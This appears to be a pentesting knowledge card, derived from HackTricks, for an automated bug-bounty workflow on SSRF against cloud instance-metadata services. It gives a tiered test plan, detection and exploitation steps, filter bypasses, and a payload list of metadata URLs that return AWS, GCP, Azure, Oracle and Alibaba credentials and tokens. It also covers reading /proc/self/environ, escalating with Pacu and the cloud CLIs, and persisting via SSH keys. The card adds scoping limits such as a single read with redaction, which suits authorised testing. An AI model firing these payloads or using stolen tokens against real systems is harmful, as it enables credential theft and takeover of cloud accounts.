# Cloud SSRF to Metadata Credential Theft

`pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.md)

> An SSRF (or file-read) primitive against a cloud-hosted workload lets an attacker reach the instance metadata service (169.254.169.254 and friends) to steal IAM/managed-identity credentials or tokens and pivot into the cloud account.

## Fire when you see (fingerprints)
- App is hosted on a cloud provider (AWS EC2/ECS/EKS/Lambda/Beanstalk, GCP GCE/Cloud Run/Functions, Azure VM/App Service, DigitalOcean, Oracle, Alibaba, IBM)
- A URL-fetcher / webhook / image importer / PDF generator / URL preview that accepts attacker-supplied URLs or IPs
- SSRF sink accepts IPv6 literals or alternate IP encodings (decimal/hex/octal)
- Path traversal / LFI able to read file:///proc/self/environ or projected service-account token files
- Error pages / stack traces that print environment variables (Lambda cred leak)
- Azure env vars IDENTITY_HEADER + IDENTITY_ENDPOINT present, or /opt/microsoft folder


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a server-side URL-fetcher / webhook / image-importer / PDF-generator / URL-preview that accepts attacker URLs or IPs (pagefetch / ssrf-rehunt leads). *do:* point the sink at a controlled collaborator host. *expect:* your host receives the server-side request = SSRF primitive live · *→* pass: P1 · fail: no server-side fetch → class not present, stop.
- [P0.2] **Environment check (decisive here):** fingerprint says origins are LeaseWeb AS60781 / OVH / Enix — bare-metal/VPS, **not** AWS/GCP/Azure; pure hosting customer. *do:* determine the *sink's* execution environment (bare-metal origin vs a separate cloud-hosted/serverless microservice). *expect:* branch — bare-metal → no IMDS, metadata cred theft is a dead end (go P4.3 internal targets); cloud side-service → proceed per provider. Controlled accounts; capture on (Chrome HAR); baseline a benign fetch.

**P1 · Surface mapping**
- [P1.1] Each confirmed fetcher: note whether it follows redirects, accepts IPv6 literals / alternate IP encodings (decimal/hex/octal), and non-http schemes (`file:`, `gopher:`).
- [P1.2] LFI / path-traversal companions able to read `file:///proc/self/environ` or projected SA-token files — the env-var cred path for ECS/EKS/Lambda/Azure-App.
- [P1.3] Internal non-cloud SSRF targets reachable from the origin (the realistic pivot on bare-metal hosting): Docker socket `/var/run/docker.sock`, K8s etcd `127.0.0.1:2379`, Rancher metadata.

**P2 · Detection probes**
- [P2.1] *do:* aim the sink at `http://169.254.169.254/`, `http://metadata.google.internal/`, and Azure `/metadata/instance?api-version=…`. *expect:* a metadata-shaped body or provider-specific error = cloud-hosted + reachable; connection refused/timeout = no IMDS (bare-metal) · *→* pass: P3 (cloud) / P4.3 (bare-metal).
- [P2.2] *do:* if a denylist blocks `169.254.169.254`, retry IPv6 `http://[fd00:ec2::254]/` (EKS `[fd00:ec2::23]`) and decimal/hex/octal forms (see url-format-bypass). *expect:* metadata reached via alternate encoding · *→* pass: P3.
- [P2.3] *do:* (env-var path) via LFI read `file:///proc/self/environ`; prefer a non-secret proof — `AWS_REGION` / `AWS_EXECUTION_ENV`, or the variable names `AWS_CONTAINER_CREDENTIALS_*`, `AWS_SESSION_TOKEN`, `IDENTITY_HEADER`/`IDENTITY_ENDPOINT` in a redacted capture. *expect:* cloud env markers present = ECS/EKS/Lambda/Azure-App · *→* pass: P3. Floor: record the variable **names** only, values redacted at capture — credential values are the described, unfired ceiling; a secret is reported, never used (Floor §1.3).

**P3 · Confirmation**
- [P3.1] *do:* baseline (sink→controlled host, benign 200) vs one-changed-variable (sink→ONE non-credential metadata index path — AWS `/latest/meta-data/` listing; GCP `/computeMetadata/v1/` — the header-less 403 missing-`Metadata-Flavor` shape already proves reachability (legacy `v1beta1/` if still live); Azure `/metadata/v1/instanceinfo`). When the IMDS requires it, the IMDSv2 token `PUT` (`X-aws-ec2-metadata-token-ttl-seconds`) or the required metadata header (`Metadata-Flavor: Google` / `Metadata: true`) may be sent through the sink (native header control, CRLF or gopher) — only to reach the index here and the one credential document in P4.1 (SYSTEM-PROMPT §8). *expect:* a provider metadata index (or a provider-specific status/timing/error shape) returned through the sink — deterministic proof the sink reaches IMDS · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* (cloud) unless the program's rules forbid it, read **ONE** credential document through the sink — AWS `/latest/meta-data/iam/security-credentials/<role>` (role name from the one `security-credentials/` listing), ECS `169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`, GCP `/instance/service-accounts/default/token`, or Azure `/metadata/identity/oauth2/token?resource=https://management.azure.com/` — redacting the secret values (`AccessKeyId`/`SecretAccessKey`/`Token`, `access_token`) at capture. *expect:* a provider-shaped credential document (key fields + `Expiration`, or `token_type` + `expires_in`) = credential theft demonstrated. Floor: one document, then STOP — no metadata sweep, no credential-path template sweep, no lateral movement; `/user-data` only if needed for the proof, and redacted. If the program's rules forbid credential reads, stop at P3.1 and write the credential path into the report as the described, unfired ceiling. The secret is reported, never used, validated or reused (Floor §1.3; SYSTEM-PROMPT §8/§13).
- [P4.2] *do:* none on-target — the retrieved credential is never used or validated: no AWS `sts get-caller-identity`, no GCP `tokeninfo?access_token=…`, no Azure API call. The redacted document (role / service-account name, field shape, `Expiration`) is the proof; the credential's permission scope is described in the report, never run. *expect:* n/a — the scope is the described ceiling. Floor: a secret is never used to authenticate (Floor §1.3) — no identity call, no resource enumeration, no Pacu, no writes.
- [P4.3] *do:* (bare-metal branch) hit an internal service — `curl http://127.0.0.1:2379/version` (etcd), docker socket `/containers/json`, Rancher metadata. *expect:* internal service responds = internal-SSRF impact (honest ceiling, not cloud-cred). Floor: single read, then stop.

**P5 · Escalation & chaining**
- [P5.1] Honest ceiling only — the demonstrated rung defines severity: the one retrieved credential document (P4.1) = credential theft demonstrated, otherwise metadata/internal reachability; what the credential could do (its permission scope) is a described, unfired ceiling. Described (never fired): GCP compute-scoped token → audience-bound ID token to reach a private Cloud Run / IAP backend (`?audience=…`); Azure mgmt/graph/vault/storage token → Key Vault secrets. Floor: GCP `setCommonInstanceMetadata` SSH-key persistence WRITES to the instance = destructive persistence → operator-approval / reference-only, never self-fire.
- [P5.2] Related chains: SSRF ← url-format-bypass (encoding evasion), SSRF ← file-inclusion/LFI (env-cred markers, names only), container-cred ↔ EC2-cred hop (IMDSv2 hop-limit permitting — described, unfired ceiling). Pivot: metadata reachable from the sink's network position.

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: benign baseline fetch + the one-changed metadata index request & raw response + (when P4.1 ran) the one credential-document request & response with secret values redacted at capture + HAR. Run the 8-gate; severity = demonstrated ceiling (the retrieved credential document when P4.1 ran — typically Critical; metadata / internal-service reachability otherwise; the credential's permission scope written as the described, unfired ceiling), NOT assumed account takeover. Note bare-metal origins may cap this at internal-SSRF only.

**P7 · Write-back**
- Record confirmed / refuted / unreached / blocked-by-control + evidence to the engagement journal (`hunt-memory/journal.jsonl`, card `cloud-ssrf`) and engagement memory (e.g. "www fetcher on LeaseWeb origin — 169.254.169.254 unreachable, no IMDS; cloud-cred path refuted; etcd/docker not exposed"). Refutations are first-class so the next session doesn't re-fire metadata payloads.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** the sink returns a provider-shaped metadata document (or an internal-target body) that the attacker's own direct fetch cannot obtain — baseline (sink→controlled collaborator, benign 200) vs one-changed-variable (sink→a metadata index / internal base path, or the ONE credential document of P4.1 with its secret values redacted at capture) — proving the server-side request reached the restricted address. A unique-token OOB callback from the target egress IP confirms the SSRF primitive even when the body is blank (blind still confirmed).
- **Success shapes:** (reachability = the index/status/shape; ONE credential document, redacted at capture, is the credential-theft rung when the program's rules allow it — never a sweep of these paths) AWS IMDSv1 GET, or IMDSv2 `PUT /latest/api/token` (`X-aws-ec2-metadata-token-ttl-seconds`) then GET with `X-aws-ec2-metadata-token`; ECS `169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`; EKS Pod Identity `169.254.170.23` / `[fd00:ec2::23]`; Lambda env creds via `file:///proc/self/environ`; GCP `metadata.google.internal` + `Metadata-Flavor: Google` (v1beta1 needs no header); Azure `/metadata/identity/oauth2/token` + `Metadata:true` (`/metadata/v1/instanceinfo` needs none); Oracle `/opc/v2/` + `Authorization: Bearer Oracle`; Alibaba `100.100.100.200`; IPv6 `[fd00:ec2::254]`. On a bare-metal/VPS origin (no IMDS) the real shape is an internal service reached (etcd `127.0.0.1:2379`, Docker socket, Rancher), not a cloud cred — absence of a metadata body there is not a negative.
- **Benign proof (floor):** capture ONE metadata index response (or one internal-service response, or a status/timing/shape delta) through the sink; then, unless the program's rules forbid it, ONE credential document (IMDSv2 token PUT / required metadata header through the sink allowed when needed to reach it) with the secret values redacted at capture — then STOP. No metadata sweep, no credential-path template sweep, `/user-data` only if needed and redacted; the credential is reported, never used, validated (no `sts get-caller-identity` / `tokeninfo`) or reused; no resource enumeration, no Pacu, no writes, no lateral movement, never `setCommonInstanceMetadata` (destructive persistence).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: a retrieved credential document is the demonstrated rung (typically Critical — credential theft demonstrated; the credential's permission scope is stated as the described, unfired ceiling); High when cloud metadata or an internal service is reached without a credential document (program forbids it, or none attached), Medium for an outbound-only DNS/HTTP callback with no internal reachability. A bare-metal origin caps this at the internal-SSRF rung.
- **Fallback:** clean deterministic oracle (metadata/internal body returned through the sink, or a unique-token OOB callback).

**Dedup:** per-input · key = each fetcher/importer sink (host + route-template + the URL/IP parameter) reaching a restricted address is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Point the sink at http://169.254.169.254/ (AWS/Azure/DO/Alibaba 100.100.100.200/Oracle) and observe metadata response
- AWS: GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ ; if IMDSv2 enforced, PUT token first
- GCP: curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/ (beta path v1beta1 needs no header)
- Azure: GET http://169.254.169.254/metadata/instance?api-version=... with header Metadata:true (instanceinfo path needs no header)
- Check AWS_CONTAINER_CREDENTIALS_RELATIVE_URI / _FULL_URI env for ECS/EKS cred endpoints
- Validate stolen GCP token scope: GET https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=... (reference only — never run on-target: a retrieved credential is never validated, Floor §1.3)


## Exploitation
- AWS EC2 IMDSv1: single GET to /latest/meta-data/iam/security-credentials/<role> returns AccessKeyId/SecretAccessKey/Token
- AWS IMDSv2: PUT /latest/api/token with X-aws-ec2-metadata-token-ttl-seconds then GET with X-aws-ec2-metadata-token header
- AWS ECS: read AWS_CONTAINER_CREDENTIALS_RELATIVE_URI (via /proc/self/environ) then GET http://169.254.170.2$URI
- AWS EKS Pod Identity: read AWS_CONTAINER_CREDENTIALS_FULL_URI + token file, GET http://169.254.170.23/v1/credentials with Authorization header
- AWS Lambda: creds in env vars (AWS_SESSION_TOKEN etc.) via file:///proc/self/environ; event data at http://localhost:9001/2018-06-01/runtime/invocation/next; or trigger error to leak env in stack trace
- GCP: fetch service-account token at /instance/service-accounts/default/token; Cloud Run/Functions-2nd-gen also fetch audience-bound identity token via ?audience=...
- GCP persistence: use compute-scoped token to POST setCommonInstanceMetadata adding an SSH key
- Azure: GET /metadata/identity/oauth2/token?resource=https://management.azure.com/ (or graph/vault/storage) with Metadata:true to mint managed-identity tokens; enumerate attached identities via WireServer 168.63.129.16 ?comp=goalstate
- Azure App/Functions: use IDENTITY_ENDPOINT + X-IDENTITY-HEADER to mint tokens
- Use stolen creds: configure AWS CLI profile (needs aws_session_token), gcloud CLOUDSDK_AUTH_ACCESS_TOKEN, or az; then enumerate/escalate with Pacu


## Escalation
> Described ceiling only — never fired. The one redacted credential document (P4.1) is the demonstrated rung; every line below USES the credential and stays the unfired ceiling (a secret is reported, never used, validated or reused — Floor §1.3; SYSTEM-PROMPT §8/§13).
- Load stolen IAM creds into AWS CLI / Pacu to enumerate permissions and privilege-escalate across the account
- GCP: add SSH key via setCommonInstanceMetadata for host access; use audience-bound ID token to reach private Cloud Run / IAP-protected backends
- Azure: management/graph/vault/storage tokens -> read Key Vault secrets, storage, impersonate all managed identities attached to the VM
- Pivot container cred + EC2 cred when metadata reachable from container (IMDSv2 hop limit permitting)


## Bypasses
- IPv6 metadata endpoint http://[fd00:ec2::254]/ bypasses denylists that only block 169.254.169.254 and its decimal/hex/octal forms (Nitro, IMDSv6 must be enabled)
- EKS Pod Identity IPv6 [fd00:ec2::23] missed by filters blocking only 169.254.170.23
- Alternate IP encodings (decimal/hex/octal) per URL Format Bypass page
- Azure /metadata/v1/instanceinfo and instanceinfo IPv4 path do NOT require the Metadata:true header (useful when header injection impossible)
- GCP v1beta1 path requires no Metadata-Flavor header
- Hardened services (IMDSv2, Azure, Oracle IMDSv2 /opc/v2 Bearer Oracle) reject X-Forwarded-For/Forwarded/X-Forwarded-Host, so proxy-pattern SSRF is blocked there


## Payloads
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://[fd00:ec2::254]/latest/meta-data/iam/security-credentials/
http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token  (Metadata-Flavor: Google)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity?audience=https://TARGET.run.app
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2021-12-13&resource=https://management.azure.com/  (Metadata:true)
http://169.254.169.254/metadata/v1/instanceinfo  (no header)
http://localhost:9001/2018-06-01/runtime/invocation/next  (Lambda event data)
curl -H 'x-ms-version: 2012-11-30' http://168.63.129.16/?comp=goalstate
http://169.254.169.254/opc/v2/instance/  (Authorization: Bearer Oracle)
http://100.100.100.200/latest/meta-data/  (Alibaba)
```


## Tools
- PACU (github.com/RhinoSecurityLabs/pacu)
- aws CLI (profile with aws_session_token)
- gcloud (CLOUDSDK_AUTH_ACCESS_TOKEN)
- az CLI (az vm identity show, az identity list)
- curl / wget


## Notes
- IMDSv2 PUT response has hop limit of 1 -> blocks access from a container inside the EC2 instance; also blocks token requests carrying X-Forwarded-For
- Digital Ocean has no role/SA credentials to steal (only instance metadata)
- IBM metadata is disabled by default
- aws_session_token is indispensable for the stolen-credential profile to work
- Azure VM can have 1 system-assigned + several user-assigned managed identities; selector object_id/client_id/msi_res_id picks one, omit for default
- WireServer/GoalState reliably reachable only from VM Agent / Run Command / Extensions context, not interactive SSH
- Kubernetes ETCD (127.0.0.1:2379), Docker socket (/var/run/docker.sock), Rancher metadata are additional internal SSRF targets


## Related
- ssrf-server-side-request-forgery (parent)
- url-format-bypass
- file-inclusion / LFI (file:///proc/self/environ)
- cloud pentesting (AWS/GCP/Azure privesc)
